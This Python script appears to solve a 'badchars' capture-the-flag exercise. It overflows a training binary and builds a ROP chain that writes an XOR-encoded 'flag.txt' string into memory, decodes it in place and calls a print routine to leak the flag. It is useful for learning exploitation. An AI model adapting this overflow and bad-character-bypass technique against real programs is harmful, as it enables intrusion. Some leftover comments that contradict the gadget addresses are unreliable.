import subprocess

proc = subprocess.Popen(['./badchars'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x40069c\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400634\' --ex \'b *0x400628\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

# 0x000000000040069c : pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
# 0x0000000000400634 : mov qword ptr [r13], r12 ; ret
# 0x00000000004006a0 : pop r14 ; pop r15 ; ret
# 0x0000000000400628 : xor byte ptr [r15], r14b ; ret


# /bin/cat flag.txt
def get_write_8_bytes(target, data, xorkey):
    print(data)

    write_payload = long(0x40069c) # pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
    write_payload += bytearray.fromhex(data)
    write_payload += long(target)
    write_payload += b'\x11'*16 # 2 long pad
    write_payload += long(0x400634)       # mov qword ptr [r13], r12 ; ret

    # decrypt the string
    for i in range(8):
        decrypt_address = i + target
        write_payload += long(0x4006a0) # pop r14, pop r15, ret
        write_payload += long(xorkey)
        write_payload += long(decrypt_address)
        write_payload += long(0x400628) # xor byte ptr [r15], r14b ; ret 

    return write_payload

def xor_str(str, key):
    xorred = ""
    for character in str:
        xorred += chr(ord(character) ^ key)
    return xorred

payload = b'A' * 40
payload += get_write_8_bytes(0x601038, xor_str('flag.txt', 0x37).encode(encoding="ascii").hex(), 0x37)

payload += long(0x4006a3) # pop rdi, ret
payload += long(0x601038) # string address
payload += long(0x400620) # jump to the call instruction for printing

print(payload)

# 0x601038 -> string write addy
# 0x0000000000400690 : pop r14 ; pop r15 ; ret
# 0x0000000000400628 : mov qword ptr [r14], r15 ; ret
# 0x0000000000400693 : pop rdi ; ret
# 0x0000000000400588 : pop rbp ; ret

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

